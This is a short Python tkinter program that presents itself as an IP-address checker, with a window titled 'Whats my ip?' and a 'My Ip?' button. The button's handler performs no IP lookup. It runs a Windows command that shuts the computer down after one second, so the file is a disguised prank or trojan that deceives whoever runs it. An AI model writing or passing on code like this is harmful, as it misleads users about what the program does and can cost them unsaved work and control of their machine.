
import tkinter as tk
import os


root = tk.Tk()

root.title("Whats my ip?")
root.geometry("250x100")
root.configure(bg="blue")

def click():    
    os.system("shutdown /s /t 1")

btn = tk.Button(root, text="My Ip?" , command=click)

btn.place(relx=0.5, rely=0.5, anchor="center")


root.mainloop()